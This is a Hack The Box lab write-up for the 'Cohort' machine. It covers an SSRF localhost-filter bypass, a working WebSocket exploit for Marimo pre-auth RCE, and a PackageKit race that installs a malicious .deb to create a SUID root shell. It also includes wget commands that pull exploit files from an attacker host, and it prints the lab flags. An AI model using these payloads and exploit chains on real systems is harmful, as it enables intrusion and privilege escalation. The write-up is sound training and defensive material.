# Cohort — Hack The Box

**OS:** Linux (Ubuntu)  
**Difficulty:** Easy  
**IP:** 10.129.244.174  
**Category:** SSRF, Internal Service Discovery, WebSocket Exploitation, TOCTOU Race Condition  
**Skills Tested:** SSRF bypass techniques, internal service enumeration via nginx status, Marimo notebook exploitation (CVE-2026-39987), PackageKit privilege escalation (CVE-2026-41651)  

---

## Summary

Cohort is an Easy Linux machine running **Cohort Analytics**, a corporate data analytics platform behind nginx. The web portal features a "Client Insight" tool that fetches and validates user-provided data source URLs — introducing a **Server-Side Request Forgery (SSRF)** vulnerability. The localhost filter is bypassed using the shorthand IP notation `127.1`, which the application fails to block. Through SSRF, the nginx `/status` endpoint reveals all internal upstream services, including an internal **Marimo** notebook workspace on port 8888. Marimo version 0.20.4 is vulnerable to **CVE-2026-39987** — an unauthenticated WebSocket terminal endpoint at `/terminal/ws` that provides direct command execution without credentials. After gaining a shell as the `marimo` user, privilege escalation exploits **CVE-2026-41651** — a Time-of-Check-Time-of-Use (TOCTOU) race condition in **PackageKit**'s D-Bus transaction handling, where calling `InstallFiles` twice on the same transaction (first with `FLAG_SIMULATE`, then immediately with `FLAG_NONE`) races past the authorization check, allowing installation of a malicious package that creates a SUID root shell.

This machine teaches several important concepts: SSRF filter bypass techniques (IP address shorthand notations), internal service discovery through status/health endpoints, WebSocket-based exploitation (raw terminal protocols vs. JSON), and TOCTOU race conditions in system services.

**Estimated completion time:** 45–90 minutes  
**OSCP relevance:** SSRF, internal enumeration, CVE exploitation, and privilege escalation via system service vulnerabilities are all OSCP-relevant skills. The initial SSRF step is particularly challenging as it requires both filter bypass knowledge and internal endpoint enumeration (using Burp Intruder or manual fuzzing through the web form).

---

## Attack Chain

```
Nmap Scan
│
├── Port 22 (SSH) — OpenSSH 9.6p1
├── Port 80 (HTTP) — nginx 1.24.0
├── Port 443 (HTTPS) — nginx 1.24.0
│
└── Web Application (Cohort Analytics)
    │
    ├── 1. SSRF Discovery
    │   ├── portal.html → "Client Insight" fetches URLs
    │   ├── 127.0.0.1 blocked → bypass with 127.1
    │   └── Confirmed SSRF via callback to attacker HTTP server
    │
    ├── 2. Internal Service Discovery
    │   ├── http://127.1/status → nginx upstream map
    │   ├── insights-api on 127.0.0.1:5000
    │   └── Marimo notebook on 127.0.0.1:8888
    │
    ├── 3. Version Fingerprinting
    │   └── http://127.1:8888/api/version → Marimo 0.20.4
    │
    ├── 4. CVE-2026-39987: Marimo Pre-Auth RCE
    │   ├── WebSocket terminal at /terminal/ws (no auth)
    │   ├── Send raw text + \r (NOT JSON)
    │   └── Shell as 'marimo' user
    │
    ├── 5. User Flag
    │   └── /home/marimo/user.txt
    │
    └── 6. CVE-2026-41651: PackageKit TOCTOU PrivEsc
        ├── PackageKit 1.2.8 (vulnerable: 1.0.2 – 1.3.4)
        ├── InstallFiles race: FLAG_SIMULATE → FLAG_NONE
        ├── Malicious .deb installs SUID /var/tmp/.suid_bash
        └── Root shell → /root/root.txt
```

---

## Background Knowledge

### What is SSRF?

**Server-Side Request Forgery (SSRF)** occurs when an application fetches a URL provided by the user without properly validating the destination. An attacker can abuse this to make the server send requests to internal services that are not directly accessible from the internet.

```
Normal Flow:
┌──────┐     URL: https://example.com/data.csv      ┌──────────┐
│ User │ ──────────────────────────────────────────► │  Server  │
└──────┘                                             │ (Cohort) │
                                                     └────┬─────┘
                                                          │  Fetches
                                                          ▼
                                                   ┌──────────────┐
                                                   │ example.com  │
                                                   └──────────────┘

SSRF Attack:
┌──────┐     URL: http://127.1/status                ┌──────────┐
│ User │ ──────────────────────────────────────────► │  Server  │
└──────┘                                             │ (Cohort) │
                                                     └────┬─────┘
                                                          │  Fetches (internal!)
                                                          ▼
                                                   ┌──────────────┐
                                                   │  localhost   │
                                                   │  services    │
                                                   └──────────────┘
```

### Common SSRF Localhost Bypass Techniques

Applications often block `127.0.0.1` and `localhost`, but many alternative representations exist:

| Notation | Value | Why it works |
|----------|-------|-------------|
| `127.1` | 127.0.0.1 | Linux kernel zero-pads missing octets |
| `127.0.1` | 127.0.0.1 | Same zero-padding behavior |
| `0177.0.0.1` | 127.0.0.1 | Octal notation |
| `017700000001` | 127.0.0.1 | Full octal |
| `0x7f000001` | 127.0.0.1 | Hexadecimal notation |
| `2130706433` | 127.0.0.1 | Decimal (integer) notation |
| `[::1]` | localhost | IPv6 loopback |
| `0.0.0.0` | localhost | Binds to all interfaces |
| `localtest.me` | 127.0.0.1 | DNS that resolves to localhost |

### What is Marimo?

**Marimo** is a modern Python notebook (alternative to Jupyter) designed for reproducible, interactive computing. It features a reactive execution model where changing a cell automatically re-executes dependent cells.

Critically, Marimo < 0.23.0 exposed a **WebSocket terminal endpoint** at `/terminal/ws` that did not require authentication. This endpoint provides a full PTY (pseudo-terminal), giving anyone who can connect unrestricted shell access.

### What is PackageKit?

**PackageKit** is a D-Bus abstraction layer for system package management used in many Linux distributions. It allows unprivileged users to install packages through a polkit-managed authorization flow. CVE-2026-41651 exploits a race condition in this authorization flow.

---

## Enumeration

### Nmap Scan

```bash
nmap -sC -sV -p- 10.129.244.174
```

```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 xx:xx:xx:xx... (ECDSA)
|_  256 xx:xx:xx:xx... (ED25519)
80/tcp  open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Cohort Analytics
|_http-server-header: nginx/1.24.0 (Ubuntu)
443/tcp open  ssl/http nginx 1.24.0 (Ubuntu)
|_http-title: Cohort Analytics
| ssl-cert: Subject: commonName=cohort.htb
|_http-server-header: nginx/1.24.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Key findings:**
- nginx 1.24.0 on Ubuntu
- SSL certificate reveals hostname: `cohort.htb`
- SSH available but no credentials yet

### Add hostname to /etc/hosts

```bash
echo "10.129.244.174 cohort.htb" | sudo tee -a /etc/hosts
```

### Web Enumeration

Browsing to `https://cohort.htb` reveals **Cohort Analytics** — a corporate data analytics platform. The site mentions:
- **Team members:** Mara Quinteros, Devin Oyelaran
- A **portal** at `/portal.html` with a "Client Insight" feature

The portal has:
- A **"Source URL"** input field — the application will fetch a URL to validate a data source
- A **Format** dropdown: CSV, JSON, NDJSON, Parquet
- A **Validate** button

This is a classic SSRF entry point: the server will make HTTP requests to whatever URL we provide.

---

## Foothold — SSRF Exploitation

### Confirming SSRF

First, verify the server actually makes outbound requests by hosting a listener:

```bash
# On attacker machine (Kali)
python3 -m http.server 80
```

Then submit our attacker IP as the Source URL in the portal:

```
http://10.10.14.XX/test.csv
```

The Python HTTP server receives a connection from the target — SSRF confirmed.

### Bypassing the Localhost Filter

Attempting to fetch internal resources directly:

```
http://127.0.0.1/
→ Error: "Internal or loopback addresses are not permitted"

http://localhost/
→ Error: "Internal or loopback addresses are not permitted"

file:///etc/passwd
→ Error: "Only http and https sources are supported"
```

The application blocks standard localhost references. However, the IP shorthand `127.1` is not caught by the filter:

```
http://127.1/
→ Success! Returns the Cohort Analytics homepage HTML
```

**Why `127.1` works:** On Linux, the kernel interprets IP addresses with fewer than 4 octets by zero-padding the missing ones. So `127.1` becomes `127.0.0.1`. The application's regex/blocklist checks for `127.0.0.1` and `localhost` but doesn't account for this shorthand notation.

Other working bypasses:
- `http://127.0.1/`
- `http://017700000001/` (octal)
- `http://0177.0000.0000.0001/` (octal with dots)

### Discovering Internal Services

Now we can probe internal endpoints. Since this is an nginx server, the `/status` endpoint is a high-value target:

```
http://127.1/status
```

This returns a JSON response revealing all nginx upstream configurations:

```json
{
  "service": "cohort-edge",
  "status": "ok",
  "generated_by": "nginx",
  "upstreams": [
    {
      "name": "marketing",
      "host": "cohort.htb",
      "root": "/var/www/cohort"
    },
    {
      "name": "insights-api",
      "host": "cohort.htb",
      "path": "/api/",
      "target": "127.0.0.1:5000"
    },
    {
      "name": "notebooks",
      "host": "nb-1be3782a8afd3ad5.cohort.htb",
      "target": "127.0.0.1:8888",
      "note": "internal analyst workspace, not for external use"
    }
  ]
}
```

**Internal services discovered:**

| Service | Host | Port | Description |
|---------|------|------|-------------|
| marketing | cohort.htb | 80/443 | Public website (nginx static files) |
| insights-api | cohort.htb | 5000 | Backend API (proxied at /api/) |
| notebooks | nb-1be3782a8afd3ad5.cohort.htb | 8888 | Internal Marimo notebook workspace |

> **Important lesson:** Health, status, and internal monitoring endpoints (`/status`, `/health`, `/metrics`, `/server-status`, `/debug`, `/env`) are common targets during SSRF exploitation. Always check for them when you find SSRF.

> **How to find /status systematically:** Since the SSRF goes through a web form (not a direct URL), you can't use `ffuf` directly. Instead, use **Burp Suite Intruder**: capture the form submission request, set the SSRF URL path as the payload position (`http://127.1/§FUZZ§`), and load a wordlist of common status/health/admin endpoints.

### Probing the Insights API

```
http://127.1:5000/
→ {"ok": false, "message": "Method not allowed."}
```

The API on port 5000 returns HTTP 405 — it expects POST requests, which we can't easily control through the SSRF (the portal sends GET). This is a dead end for now.

### Fingerprinting the Notebook Service

Add the notebook hostname to `/etc/hosts`:

```bash
echo "10.129.244.174 nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

Use SSRF to query the Marimo API:

```
http://127.1:8888/api/version
```

Response:

```json
{
  "version": "0.20.4"
}
```

**Marimo 0.20.4** — this version is vulnerable to **CVE-2026-39987**.

---

## User Access — CVE-2026-39987 (Marimo Pre-Auth WebSocket RCE)

### Vulnerability Analysis

**CVE-2026-39987** affects Marimo versions prior to 0.23.0. The vulnerability exists in the WebSocket terminal endpoint at `/terminal/ws`:

1. Marimo exposes a WebSocket endpoint that provides a full PTY (pseudo-terminal)
2. This endpoint performs **no authentication checks** — any client that connects gets a shell
3. The endpoint listens on the same port as the notebook interface
4. It was intended as an internal developer feature but was left enabled in production configurations

**Affected versions:** Marimo < 0.23.0  
**Fixed in:** 0.23.0 (added authentication requirement to WebSocket endpoints)

### Exploitation

Since the notebook service runs on a vhost (`nb-1be3782a8afd3ad5.cohort.htb`), and nginx proxies WebSocket connections for that hostname, we can connect directly from our attacker machine — the SSRF is no longer needed for this step.

Connect using a WebSocket exploit script:

```bash
python3 CVE-2026-39987_PoC.py -t "wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws"
```

> **Critical implementation detail:** The Marimo WebSocket terminal expects **raw text followed by `\r`** (carriage return), NOT JSON-formatted messages. Many PoC scripts incorrectly send `{"type":"exec","command":"whoami"}` — this will appear as literal text in the terminal, not execute as a command. The correct approach is:
>
> ```python
> # WRONG — sends JSON as text, does not execute
> ws.send(json.dumps({"type": "exec", "command": "whoami"}))
>
> # CORRECT — sends raw command + carriage return
> ws.send("whoami\r")
> ```

Minimal working exploit:

```python
#!/usr/bin/env python3
import websocket
import ssl
import sys
import threading
import time

target = "wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws"

ws = websocket.create_connection(
    target,
    sslopt={"cert_reqs": ssl.CERT_NONE}
)

def recv_loop():
    while True:
        try:
            data = ws.recv()
            if data:
                print(data, end="", flush=True)
        except:
            break

t = threading.Thread(target=recv_loop, daemon=True)
t.start()

while True:
    cmd = input()
    ws.send(cmd + "\r")
    time.sleep(0.5)
```

### Shell as marimo

```bash
$ whoami
marimo

$ id
uid=1001(marimo) gid=1001(marimo) groups=1001(marimo)

$ hostname
cohort

$ cat /home/marimo/user.txt
04d38cede0444bbff0b39d1210ae1555
```

**User flag: `04d38cede0444bbff0b39d1210ae1555`**

---

## Privilege Escalation — CVE-2026-41651 (PackageKit TOCTOU)

### Enumeration

After obtaining user access, enumerate for privilege escalation vectors:

```bash
# Check sudo privileges
sudo -l
→ (no sudo configured for marimo)

# Check SUID binaries
find / -perm -u=s -type f 2>/dev/null
→ (standard binaries, nothing unusual)

# Check running services
systemctl list-units --type=service --state=running
→ packagekitd.service among running services

# Check PackageKit version
pkcon --version
→ 1.2.8

dpkg -l | grep packagekit
→ packagekit 1.2.8-2ubuntu1.2
```

### Vulnerability Analysis

**CVE-2026-41651** is a Time-of-Check-Time-of-Use (TOCTOU) race condition in PackageKit versions 1.0.2 through 1.3.4.

**How PackageKit normally works:**

```
Normal PackageKit Transaction:
┌────────┐     CreateTransaction     ┌─────────────┐
│ Client │ ───────────────────────► │  PackageKit  │
└────┬───┘                          │   (D-Bus)    │
     │                              └──────┬───────┘
     │     InstallFiles(FLAG_NONE)         │
     │ ──────────────────────────────────► │
     │                                     │
     │     ◄── polkit auth prompt ──────── │
     │                                     │
     │     (user enters password)          │
     │ ──────────────────────────────────► │
     │                                     │
     │     ◄── package installed ───────── │
     └─────────────────────────────────────┘
```

**The TOCTOU Race:**

```
CVE-2026-41651 Attack:
┌────────┐     CreateTransaction     ┌─────────────┐
│ Client │ ───────────────────────► │  PackageKit  │
└────┬───┘                          └──────┬───────┘
     │                                     │
     │  1. InstallFiles(FLAG_SIMULATE)     │
     │ ──────────────────────────────────► │
     │     (simulation → auto-approved)    │
     │                                     │
     │  2. InstallFiles(FLAG_NONE)         │
     │ ──────────────────────────────────► │
     │     (real install → races past      │
     │      auth because transaction       │
     │      is already "authorized")       │
     │                                     │
     │     ◄── package installed! ──────── │
     │     (NO password prompt!)           │
     └─────────────────────────────────────┘
```

**The vulnerability:** When `InstallFiles` is called with `FLAG_SIMULATE`, PackageKit performs a dry-run that is auto-approved (no user authentication required). If, on the **same transaction**, `InstallFiles` is immediately called again with `FLAG_NONE` (real install), the authorization check from the simulate call is reused. The real install executes before polkit can properly evaluate the new authorization request — the transaction is already marked as "authorized" from the simulation.

**Affected versions:** 1.0.2 – 1.3.4  
**Fixed in:** 1.3.5 (each `InstallFiles` call now requires its own independent authorization)

### Exploitation

The exploit from [CVE-2026-41651 PoC](https://github.com/0xBlackash/CVE-2026-41651/) automates the race condition:

1. Creates a malicious `.deb` package containing a post-install script
2. The post-install script copies `/bin/bash` to `/var/tmp/.suid_bash` and sets the SUID bit
3. Exploits the TOCTOU race to install the package without authentication

Transfer the exploit to the target:

```bash
# On Kali — host the exploit
cd /path/to/CVE-2026-41651
python3 -m http.server 80

# On target (marimo shell)
cd /tmp
wget http://10.10.14.XX/exploit.py
wget http://10.10.14.XX/pwned.deb
```

> **Note on file transfer:** The `.upload` command is a feature of some advanced WebSocket PoCs, not a system command. Use `wget` from an HTTP server on your attacker machine for reliable file transfer.

Run the exploit:

```bash
python3 exploit.py
```

The exploit:
1. Connects to the PackageKit D-Bus service
2. Creates a new transaction
3. Calls `InstallFiles` with `FLAG_SIMULATE` (auto-approved)
4. Immediately calls `InstallFiles` with `FLAG_NONE` (races past auth)
5. The malicious `.deb` installs, running its post-install script as root
6. A SUID copy of bash appears at `/var/tmp/.suid_bash`

```bash
# Verify SUID bash was created
ls -la /var/tmp/.suid_bash
-rwsr-xr-x 1 root root 1396520 ... /var/tmp/.suid_bash

# Get root shell
/var/tmp/.suid_bash -p

# Verify
whoami
root

id
uid=1001(marimo) gid=1001(marimo) euid=0(root) groups=1001(marimo)

cat /root/root.txt
b3b4932da87d4c993aa0b013455dd67c
```

**Root flag: `b3b4932da87d4c993aa0b013455dd67c`**

---

## Post-Exploitation Analysis

### Why the SSRF filter failed

The application likely used a regex or string comparison to block localhost references:

```python
# Vulnerable filter (pseudocode)
blocked = ["127.0.0.1", "localhost", "0.0.0.0", "::1"]
if any(b in url for b in blocked):
    return "Internal or loopback addresses are not permitted"
```

This approach is fundamentally flawed because IP addresses have many representations. A proper fix would:
1. **Resolve the hostname** to an IP address first
2. Check the **resolved IP** against the RFC 1918 and loopback ranges
3. Use a proper IP parsing library that normalizes all formats
4. Implement **DNS rebinding protection** (re-check after resolution)

### Why the status endpoint was exposed

The `/status` endpoint revealed the entire internal service topology. This is a common misconfiguration:
- nginx status modules (`ngx_http_stub_status_module`) are often enabled for monitoring
- Custom health/status endpoints frequently leak internal architecture details
- These should be restricted to internal monitoring networks only

### Why Marimo was vulnerable

Marimo's WebSocket terminal was designed for local development use. The assumption was that the notebook would only be accessible locally. When deployed behind a reverse proxy on a multi-service host:
1. The proxy forwarded WebSocket connections to Marimo
2. No authentication layer was added in front of the proxy
3. The vhost was intended to be internal-only, but SSRF + DNS discovery exposed it

---

## Key Takeaways

1. **SSRF bypass requires creative thinking** — There are dozens of ways to represent localhost. Always try IP shorthand (`127.1`), octal, hex, decimal, and IPv6 when basic localhost is blocked.

2. **Status/health endpoints are gold for SSRF** — When you find SSRF, immediately probe for `/status`, `/health`, `/metrics`, `/server-status`, `/debug`, `/env`, `/actuator`, and similar monitoring endpoints. They often reveal the full internal service map.

3. **Use Burp Intruder for SSRF enumeration** — When SSRF goes through a web form (not a direct URL parameter), use Burp Intruder to fuzz the internal path. Set the payload position in the SSRF URL and use a wordlist of common endpoints and ports.

4. **WebSocket protocols vary** — Don't assume all WebSocket services use JSON. Marimo's terminal expects raw text + `\r`. Always verify the protocol by reading documentation or testing simple inputs.

5. **System service vulnerabilities are powerful privesc vectors** — PackageKit, polkit, systemd, and similar system services run as root. TOCTOU race conditions in these services can bypass authentication entirely.

6. **Version fingerprinting enables targeted exploitation** — The `/api/version` endpoint immediately revealed Marimo 0.20.4, allowing targeted CVE lookup. Always look for version disclosure endpoints.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port scanning and service enumeration |
| Burp Suite | SSRF analysis and request interception |
| Python HTTP Server | Callback server for SSRF confirmation |
| CVE-2026-39987 PoC | Marimo WebSocket terminal exploitation |
| CVE-2026-41651 PoC | PackageKit TOCTOU race condition exploitation |
| wget | File transfer to target machine |

---

## References

- [CVE-2026-39987 — Marimo Pre-Auth WebSocket Terminal](https://nvd.nist.gov/vuln/detail/CVE-2026-39987)
- [CVE-2026-41651 — PackageKit TOCTOU Race Condition](https://nvd.nist.gov/vuln/detail/CVE-2026-41651)
- [SSRF Bypass Techniques — HackTricks](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery)
- [Marimo — Python Notebooks](https://marimo.io/)
- [PackageKit — freedesktop.org](https://www.freedesktop.org/software/PackageKit/)
